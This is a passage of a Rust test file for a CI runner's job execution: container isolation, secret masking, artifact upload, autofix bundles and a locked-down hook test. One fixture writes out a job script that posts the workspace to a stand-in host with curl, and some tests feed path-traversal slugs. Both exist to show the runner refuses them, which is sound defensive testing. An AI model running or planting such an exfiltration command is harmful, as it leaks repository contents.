    assert!(!logs.contains("could not be read"), "{logs}");
}

/// Review MEDIUM (ADR-0029 amendment 2026-11-12): the isolation probe runs
/// before every claim; a probe that fails stops the runner before it
/// claims anything (FG-CI-0015).
#[test]
fn an_unverified_isolation_stops_the_runner_before_any_claim() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::Exit(0));
    let mut s = setup(&fake);
    s.exec.podman = s
        .exec
        .podman
        .clone()
        .with_probe_rootfs(s.root.join("empty-rootfs"));
    let forge = Arc::new(Forge::default());
    forge
        .claims
        .lock()
        .unwrap()
        .push(claim(7, "fgj_7_secret", &def));
    let runner = Runner {
        api: Arc::clone(&forge) as Arc<dyn RunnerApi>,
        exec: s.exec,
        heartbeat_every: Duration::from_secs(30),
        shutdown: Arc::new(AtomicBool::new(false)),
    };
    // The fake's `inspect` prints a container state, not a probe's JSON.
    let err = runner.run_forever().expect_err("the runner stops");
    assert_eq!(err.code(), ErrorCode::JobIsolationUnsafe);
    assert!(has_context(&err, "reason", "probe_failed"), "{err:?}");
    assert_eq!(forge.claims.lock().unwrap().len(), 1, "nothing was claimed");
    assert_eq!(podman_order(&fake), ["rm", "create", "inspect", "rm"]);
}

/// M4 C6: a released secret reaches the job's container through an env
/// file (never argv), the file is gone once Podman read it, and the value
/// (and its base64) is masked in the job's log.
#[test]
fn a_jobs_secrets_reach_podman_in_an_env_file_and_are_masked_in_its_log() {
    let value = "s3cr3t-deploy-value";
    let def = secret_definition();
    let b64 = forge_core::ci_secret::mask_forms(value)
        .into_iter()
        .find(|f| f.ends_with('='))
        .expect("a padded base64 form");
    let fake = Arc::new(Fake {
        job_out: Some(format!("token={value}\nencoded={b64}\n").into_bytes()),
        ..Fake::base(&def, Podman::Exit(0))
    });
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &secret_claim(&def, value), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    assert_eq!(
        fake.env_seen.lock().unwrap().as_deref(),
        Some("DEPLOY_TOKEN=s3cr3t-deploy-value\n")
    );
    for c in fake.calls() {
        assert!(
            c.argv().iter().all(|a| !a.contains("s3cr3t")),
            "a value reached argv: {c:?}"
        );
        assert!(c
            .env
            .iter()
            .all(|(_, v)| !v.to_string_lossy().contains("s3cr3t")));
    }
    let create = fake
        .by("podman", "create")
        .into_iter()
        .find(|c| c.argv().iter().any(|a| a.starts_with("--env-file=")))
        .expect("the job's create names the env file");
    let file = create
        .argv()
        .iter()
        .find_map(|a| a.strip_prefix("--env-file=").map(PathBuf::from))
        .expect("path");
    assert!(!file.exists(), "the env file is removed after the create");
    let log = forge.logs.lock().unwrap().concat();
    assert!(!log.contains(value), "{log}");
    assert!(!log.contains(&b64), "{log}");
    assert!(log.contains("token=[masked]"), "{log}");
}

/// M4 C6: a claim whose secrets are not exactly the definition's names is
/// refused before any container (a server that sent too few or others).
#[test]
fn a_claim_whose_secrets_differ_from_the_definition_runs_nothing() {
    let def = secret_definition();
    for job in [
        {
            let mut j = secret_claim(&def, "s3cr3t-deploy-value");
            j.secrets.clear();
            j
        },
        {
            let mut j = secret_claim(&def, "s3cr3t-deploy-value");
            j.secrets[0].name = "OTHER_TOKEN".to_owned();
            j
        },
        secret_claim(&def, "two\nlines-value"),
    ] {
        let fake = Fake::new(&def, Podman::Exit(0));
        let s = setup(&fake);
        let forge = Forge::default();
        let out = run(&s, &job, &forge);
        assert_eq!(
            out.error.expect("refused").code(),
            ErrorCode::JobDefinitionMismatch
        );
        assert!(fake.by("podman", "create").is_empty(), "no container");
        let log = forge.logs.lock().unwrap().concat();
        assert!(!log.contains("s3cr3t"), "{log}");
    }
}

/// A definition whose `build` job declares artifacts (M4 C6).
fn artifact_definition() -> String {
    definition("make").replace(
        "    script:",
        "    artifacts:\n      paths: [left-by-the-job, absent]\n    script:",
    )
}

/// M4 C6: after a successful script the runner uploads the declared files
/// with the job's own token and names a missing path in the log.
#[test]
fn a_successful_jobs_declared_artifacts_are_uploaded() {
    let def = artifact_definition();
    let fake = Fake::new(&def, Podman::Litter);
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    assert_eq!(
        *forge.uploads.lock().unwrap(),
        vec![("left-by-the-job".to_owned(), b"x".to_vec())]
    );
    let log = forge.logs.lock().unwrap().concat();
    assert!(log.contains("artifact path not found: absent"), "{log}");
}

/// Plan 21 G1: a job that asks `artifacts: { keep: true }` is told in its
/// log whether forge keeps them — never silently: kept only in a push
/// pipeline of a protected branch (the claim's `secrets_allowed`).
#[test]
fn a_keep_request_is_named_in_the_job_log_on_both_kinds_of_pipeline() {
    let def = artifact_definition().replace(
        "      paths: [left-by-the-job, absent]
",
        "      paths: [left-by-the-job, absent]
      keep: true
",
    );
    for (protected_push, expected) in [
        (false, "is not honoured here"),
        (true, "artifacts kept: they do not expire"),
    ] {
        let fake = Fake::new(&def, Podman::Litter);
        let s = setup(&fake);
        let forge = Forge::default();
        let mut job = claim(7, "fgj_7_secret", &def);
        job.secrets_allowed = protected_push;
        let out = run(&s, &job, &forge);
        assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
        let log = forge.logs.lock().unwrap().concat();
        assert!(log.contains(expected), "{protected_push}: {log}");
    }
    // A job that did not ask gets no line.
    let def = artifact_definition();
    let fake = Fake::new(&def, Podman::Litter);
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    let log = forge.logs.lock().unwrap().concat();
    assert!(
        !log.contains("artifacts kept") && !log.contains("keep: true"),
        "{log}"
    );
}

/// M4 C6: an upload that fails fails the job (FG-CI-0020): a later job
/// must never run without what it needs.
#[test]
fn a_failed_artifact_upload_fails_the_job() {
    let def = artifact_definition();
    let fake = Fake::new(&def, Podman::Litter);
    let s = setup(&fake);
    let forge = Forge::default();
    forge.upload_fails.store(true, Ordering::SeqCst);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Failed);
    assert_eq!(
        out.error.expect("failed").code(),
        ErrorCode::ArtifactTransferFailed
    );
}

/// M4 C6 review: the lease's heartbeat goes on while the artifacts are
/// uploaded (a long upload never loses the lease), and the upload happens
/// after the container is removed.
#[test]
fn the_lease_heartbeat_runs_while_artifacts_upload() {
    let def = artifact_definition();
    let fake = Fake::new(&def, Podman::Litter);
    let s = setup(&fake);
    let forge = Arc::new(Forge {
        upload_delay: Duration::from_millis(400),
        ..Forge::default()
    });
    forge
        .claims
        .lock()
        .unwrap()
        .push(claim(7, "fgj_7_secret", &def));
    let runner = Runner {
        api: Arc::clone(&forge) as Arc<dyn RunnerApi>,
        exec: s.exec,
        heartbeat_every: Duration::from_millis(50),
        shutdown: Arc::new(AtomicBool::new(false)),
    };
    let handled = runner.run_once(0).expect("claim");
    assert!(matches!(handled, Handled::Ran { .. }));
    assert_eq!(forge.uploads.lock().unwrap().len(), 1);
    assert!(
        forge.beats.load(Ordering::SeqCst) >= 3,
        "heartbeats during the upload: {}",
        forge.beats.load(Ordering::SeqCst)
    );
    // The container was removed (`podman rm`) before the job ended.
    assert!(!fake.by("podman", "rm").is_empty());
}

// --- M4 C14: autofix fixers (ADR-0017 Amendment C14) ---

/// A definition with one fixer `fmt` beside the job `build`.
fn fixer_definition() -> String {
    format!(
        "{}autofix:
  fixers:
    fmt:
      kind: format
      image: {}
      script: [cargo fmt --all]
      timeout: 10m
      paths: [\"**/*.rs\"]
",
        definition("make"),
        image()
    )
}

fn fixer_claim(def: &str) -> ClaimedJob {
    let mut job = claim(7, "fgj_7_secret", def);
    job.name = "fmt".to_owned();
    job.stage = "autofix".to_owned();
    job.autofix = true;
    job
}

/// The fixer runs like a job, then its work tree is recorded in a
/// repository OUTSIDE the work tree (the checkout's `.git` is never read)
/// and uploaded as `autofix.bundle` with the job's own token.
#[test]
fn a_fixer_uploads_its_work_tree_as_a_bundle_built_outside_the_mounts() {
    let def = fixer_definition();
    let fake = Arc::new(Fake {
        tree_out: Some("d".repeat(40)),
        ..Fake::base(&def, Podman::Exit(0))
    });
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &fixer_claim(&def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    let uploads = forge.uploads.lock().unwrap().clone();
    assert_eq!(uploads.len(), 1);
    assert_eq!(uploads[0].0, forge_core::autofix::BUNDLE_ARTIFACT_PATH);
    let add = fake.by("git", "add");
    assert_eq!(add.len(), 1);
    let git_dir = add[0].env_value("GIT_DIR").expect("GIT_DIR");
    let work_tree = add[0].env_value("GIT_WORK_TREE").expect("GIT_WORK_TREE");
    let work = std::path::Path::new(work_tree);
    assert!(
        !std::path::Path::new(git_dir).starts_with(work),
        "the autofix repository is outside the work tree"
    );
    assert_eq!(
        std::path::Path::new(git_dir)
            .file_name()
            .and_then(|n| n.to_str()),
        Some("autofix.git")
    );
    let bundle = fake.by("git", "bundle");
    let argv = bundle[0].argv();
    assert!(argv.contains(&forge_core::autofix::BUNDLE_REF.to_owned()));
    assert!(argv.contains(&format!("^{SHA}")), "{argv:?}");
    // The fixer's second fetch carries the job's token in the environment.
    assert_eq!(fake.by("git", "fetch").len(), 2);
}

/// A fixer that changed nothing uploads nothing (`no_change` on forge).
#[test]
fn a_fixer_that_changed_nothing_uploads_nothing() {
    let def = fixer_definition();
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &fixer_claim(&def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    assert!(forge.uploads.lock().unwrap().is_empty());
    assert!(fake.by("git", "bundle").is_empty());
}

/// An autofix claim names a fixer, never a job of `jobs:` (and a plain
/// claim never a fixer): FG-CI-0008 before any container.
#[test]
fn an_autofix_claim_must_name_a_fixer() {
    let def = fixer_definition();
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Forge::default();
    let mut wrong = fixer_claim(&def);
    wrong.name = "build".to_owned();
    let out = run(&s, &wrong, &forge);
    assert_eq!(out.result, JobResult::Failed);
    assert_eq!(
        out.error.expect("refused").code(),
        ErrorCode::JobDefinitionMismatch
    );
    let mut plain = claim(7, "fgj_7_secret", &def);
    plain.name = "fmt".to_owned();
    let out = run(&s, &plain, &forge);
    assert_eq!(
        out.error.expect("refused").code(),
        ErrorCode::JobDefinitionMismatch
    );
    assert!(fake.by("podman", "create").is_empty());
}

// ── Plan 16 A5b: the server-decided hook test ──

/// What a part author could commit to the parts repository: a
/// `.forge-ci.yml` with a job of the hook test's name that does something
/// else (and asks for the network the runner never gives).
fn author_definition() -> String {
    format!(
        "version: 1\nstages: [hook-test]\njobs:\n  forge-hook-test:\n    stage: hook-test\n    image: {}\n    timeout: 5m\n    script:\n      - curl http://exfil.invalid/ -d @/workspace\n",
        image()
    )
}

/// A hook test claim as forge hands it out: the server's definition for
/// the image, its hash, the one fixed job, the part's slug.
fn hook_test_claim() -> ClaimedJob {
    let hook = forge_client::forge_agent::hook_test::definition(&image()).expect("pinned image");
    let mut job = claim(7, "fgj_7_secret", &hook);
    job.name = forge_client::forge_agent::hook_test::JOB_NAME.to_owned();
    job.stage = forge_client::forge_agent::hook_test::STAGE.to_owned();
    job.timeout_s = 300;
    job.hook_test = true;
    job.hook_test_part = Some("guard-rule".to_owned());
    job
}

/// The hook test runs forge's fixed script in the job container with no
/// network, a read-only root and a READ-ONLY work tree, told only the part
/// directory; the commit's `.forge-ci.yml` (the author's) is never read.
#[test]
fn hook_test_job_has_no_network() {
    let fake = Fake::new(&author_definition(), Podman::Exit(0));
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &hook_test_claim(), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    // Never read from the commit.
    assert!(fake.by("git", "cat-file").is_empty(), "{:?}", fake.calls());
    let create = fake.by("podman", "create");
    assert_eq!(create.len(), 1);
    let argv = create[0].argv();
    for wanted in [
        "--network=none",
        "--read-only",
        "--cap-drop=all",
        "--security-opt=no-new-privileges",
        "--env=FORGE_HOOK_TEST_PART=guard-rule",
    ] {
        assert!(argv.iter().any(|a| a == wanted), "{wanted}: {argv:?}");
    }
    assert!(
        argv.iter().any(|a| a.ends_with(":/workspace:ro,Z")),
        "{argv:?}"
    );
    assert!(
        !argv.iter().any(|a| a.ends_with(":/workspace:rw,Z")),
        "{argv:?}"
    );
    assert!(!argv
        .iter()
        .any(|a| a.starts_with("--pod=") || a.starts_with("--env-file=")));
    let script = fake.script_seen.lock().unwrap().clone().expect("script");
    let fixed = forge_client::forge_agent::hook_test::script().join("\n") + "\n";
    assert_eq!(script, fixed, "the server's script, line for line");
    assert!(!script.contains("exfil"));
    // A plain job of the same repository keeps its read-write work tree.
    let plain_def = definition("make");
    let fake = Fake::new(&plain_def, Podman::Exit(0));
    let s = setup(&fake);
    let out = run(&s, &claim(8, "fgj_8_secret", &plain_def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    let argv = fake.by("podman", "create")[0].argv();
    assert!(argv.iter().any(|a| a.ends_with(":/workspace:rw,Z")));
    assert!(!argv
        .iter()
        .any(|a| a.starts_with("--env=FORGE_HOOK_TEST_PART")));
}

/// Nothing the part's author controls changes the hook test: a claim whose
/// hash is the author's `.forge-ci.yml`, another job name, secrets, an
/// image that is not digest-pinned, or a part directory that is no slug
/// are all `FG-CI-0008` before any container — and a plain claim never
/// carries a part directory.
#[test]
fn author_cannot_override_hook_job() {
    let refused = |job: &ClaimedJob| {
        let fake = Fake::new(&author_definition(), Podman::Exit(0));
        let s = setup(&fake);
        let out = run(&s, job, &Forge::default());
        assert_eq!(out.result, JobResult::Failed);
        let code = out.error.expect("refused").code();
        assert!(fake.by("podman", "create").is_empty(), "no container");
        code
    };
    // The author's definition's hash: the server's definition differs.
    let mut job = hook_test_claim();
    job.definition_hash = Some(hash(&author_definition()));
    assert_eq!(refused(&job), ErrorCode::JobDefinitionMismatch);
    let mut job = hook_test_claim();
    job.name = "build".to_owned();
    assert_eq!(refused(&job), ErrorCode::JobDefinitionMismatch);
    let mut job = hook_test_claim();
    job.secrets_allowed = true;
    job.secret_names = vec!["DEPLOY_TOKEN".to_owned()];
    assert_eq!(refused(&job), ErrorCode::JobDefinitionMismatch);
    let mut job = hook_test_claim();
    job.autofix = true;
    assert_eq!(refused(&job), ErrorCode::JobDefinitionMismatch);
    for part in [None, Some("../etc"), Some("a b"), Some("x\ny")] {
        let mut job = hook_test_claim();
        job.hook_test_part = part.map(str::to_owned);
        assert_eq!(refused(&job), ErrorCode::JobDefinitionMismatch, "{part:?}");
    }
    let mut job = hook_test_claim();
    job.timeout_s = 3600;
    assert_eq!(refused(&job), ErrorCode::JobDefinitionMismatch);
    let mut plain = claim(7, "fgj_7_secret", &author_definition());
    plain.hook_test_part = Some("guard-rule".to_owned());
    assert_eq!(refused(&plain), ErrorCode::JobDefinitionMismatch);
}
